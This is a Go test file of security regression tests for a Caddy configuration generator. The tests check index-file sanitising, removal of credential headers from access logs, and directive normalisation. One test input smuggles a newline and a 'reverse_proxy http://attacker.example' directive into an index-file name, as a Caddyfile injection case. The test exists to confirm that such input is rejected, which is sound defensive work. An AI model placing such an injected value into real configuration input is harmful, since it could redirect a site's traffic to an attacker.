package caddy

import (
	"strings"
	"testing"
)

// P2/P3 security regression tests (audit batch 2).

func TestWriteStaticBlockRejectsCaddyfileInjectionViaIndexFiles(t *testing.T) {
	var b strings.Builder
	writeStaticBlock(&b, "", "/srv/site", false, false, []string{
		"index.html",
		"evil\nreverse_proxy http://attacker.example",
		"bad{directive}",
		"sp ace.html",
	})
	out := b.String()
	if strings.Contains(out, "attacker.example") || strings.Contains(out, "bad{") || strings.Contains(out, "sp ace.html") {
		t.Fatalf("injected index entry reached the Caddyfile: %q", out)
	}
	if !strings.Contains(out, "index index.html") {
		t.Fatalf("legit index entry dropped: %q", out)
	}
}

func TestWriteAccessLogDeletesCredentialHeaders(t *testing.T) {
	var b strings.Builder
	writeAccessLog(&b, "/var/log", "site")
	out := b.String()
	for _, want := range []string{
		"request>headers>Cookie delete",
		"request>headers>Authorization delete",
		"request>headers>Proxy-Authorization delete",
		"request>headers>X-Api-Key delete",
		"request>headers>X-Urmail-Internal-Secret delete",
		"request>headers>X-Internal-Secret delete",
		"request>headers>X-Telegram-Bot-Api-Secret-Token delete",
		"resp_headers>Set-Cookie delete",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("access log filter missing %q:\n%s", want, out)
		}
	}
}

func TestWriteNormalizedCustomDirectivesUsesTabs(t *testing.T) {
	var b strings.Builder
	writeNormalizedCustomDirectives(&b, "  header {\n    X-Test 1\n  }\n\n  respond /ping 200  ")
	want := "\theader {\n\t\tX-Test 1\n\t}\n\trespond /ping 200\n"
	if got := b.String(); got != want {
		t.Fatalf("normalized directives =\n%q\nwant\n%q", got, want)
	}
}
